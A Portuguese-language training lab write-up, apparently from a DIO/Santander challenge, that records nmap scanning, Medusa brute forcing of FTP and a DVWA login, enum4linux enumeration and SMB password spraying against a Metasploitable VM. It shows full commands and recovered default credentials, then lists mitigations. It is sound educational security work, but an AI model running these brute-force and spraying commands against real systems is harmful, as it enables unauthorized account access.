# Desafio de Cibersegurança — DIO em parceria com o banco Santander

Segue os registros do meu passo a passo par a realização do Desafio, descrevendo o que realizei os meus erros, e no final com possiveis mitigações para estas brechas.
Obs. Irei me referir a Virtual Machine metasploitable apenas como VM. Durante o processo instalei o kitty para usar como terminal, ocasionando a diferença de terminais entre as imagens.


## Reconhecimento e Varredura de Rede

Após iniciar a VM e realizar o login local, identifiquei o endereço IP do alvo com o comando `ifconfig` retornando o ip: `192.168.56.101`.

### Teste de conectividade
No Kali Linux, validei a comunicação com a VM utilizando o comando `ping -c 4 192.168.56.101` e tendo como retorno:
```bash

PING 192.168.56.101 (192.168.56.101) 56(84) bytes of data.
64 bytes from 192.168.56.101: icmp_seq=1 ttl=64 time=0.407 ms
64 bytes from 192.168.56.101: icmp_seq=2 ttl=64 time=0.396 ms
64 bytes from 192.168.56.101: icmp_seq=3 ttl=64 time=0.378 ms
64 bytes from 192.168.56.101: icmp_seq=4 ttl=64 time=0.397 ms

--- 192.168.56.101 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3053ms
rtt min/avg/max/mdev = 0.378/0.394/0.407/0.010 ms

```
Realizando a Varredura de portas com `nmap -sV -p 20-445 192.168.56.102` em minha primeira tentativa, apontei por engano para o IP 192.168.56.102, retornando apenas portas filtradas e retornando `no-response`:

```Bash
Nmap scan report for 192.168.56.102
Host is up (0.00027s latency).
All 426 scanned ports on 192.168.56.102 are in ignored states.
Not shown: 426 filtered tcp ports (no-response)
```

Corrigindo para o IP real da VM (192.168.56.101), identifiquei diversos serviços ativos e portas abertas:

```bash 
nmap -sV -p 20-445 192.168.56.101

Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 16:46 -0500
Nmap scan report for 192.168.56.101
Host is up (0.00021s latency).
Not shown: 417 closed tcp ports (reset)
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp  open  telnet      Linux telnetd
25/tcp  open  smtp        Postfix smtpd
53/tcp  open  domain      ISC BIND 9.4.2
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp open  rpcbind     2 (RPC #100000)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
Service Info: Host:  metasploitable.localdomain; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 13.82 seconds
```

### Teste de Acesso e Brute Force via FTP

Tentei conectar diretamente via FTP utilizando o usuário kali e senha kali, mas o acesso foi negado (530 Login incorrect).

Para automatizar os testes e tentar a entrada a força, criei as listas users.txt e pass.txt com os comandos `echo` e executei o Medusa contra o serviço FTP:

```bash 
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]

```
Consegui então a credencial: msfadmin / msfadmin

E reaproveitando as wordlists criadas anteriormente, configurei o Medusa para testar combinações no web DVWA:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6

```

 Com as credências encontradas consegui realizar o login com o acesso: admin / password.

### Enumeração SMB e Password Spraying

Coletando de informações com Enum4linux, eu mapeei usuários e compartilhamentos ativos na rede salvando a saída completa no arquivo enum4_output.txt encontrada dentre os arquivos no github:


```Bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
```

## Password Spraying com Medusa

Com base nos usuários identificados, gerei listas específicas para o serviço SMB:

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

Executei o ataque controlando o número de threads e tempo entre tentativas pelos parâmetros `-t 2` e `-T 50`:

```bash 
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

### Validação de acesso com smbclient

Para confirmar a validade da credencial (msfadmin / msfadmin), listei os diretórios compartilhados na VM:

```bash 
smbclient -L //192.168.56.101 -U msfadmin

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!:wq:
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE
```
Para finalizarmos algumas possíveis mitigações para estes problemas poderiam ser por exêmplo:

**Eliminação de credenciais padrão e fracas:** Alterar usuários e senhas faceis ou simples (`msfadmin/msfadmin` e `admin/password`) por senhas fortes, longas e complexas.

**Bloqueio de conta e Rate Limiting:** Implementar políticas de bloqueio temporário após múltiplas tentativas falhas de login para neutralizar ataques de força bruta e Password Spraying realizados com ferramentas como o Medusa.

**Atualização de versão:** A versão atual do vsftpd possui vulnerabilidade conhecidas. Manter o serviço atualizado e adicionar o (MFA) Autenticação de multiplo fator.

**Substituir por protocolos mais seguros:** Uitilizando por exemplo o **FTPS**.
**Proteção contra força bruta no login:** Implementar CAPTCHA, atraso progressivo entre tentativas nos formulários.

**Princípio do Menor Privilégio:** Restringir o acesso aos compartilhamentos administrativos para qualquer user do sistema, limitando permissões apenas aos usuários estritamente necessários.

**Segmentação e Firewall:** Configurar Firewall para liberar apenas as portas estritamente necessárias e restringir o acesso administrativo (portas 22, 139, 445) a endereços IP apenas para IP/users confiáveis.

Com o acesso validado nas três etapas do desafio (FTP, Web e SMB), finalizei todas as etapas propostas pelo desafio.
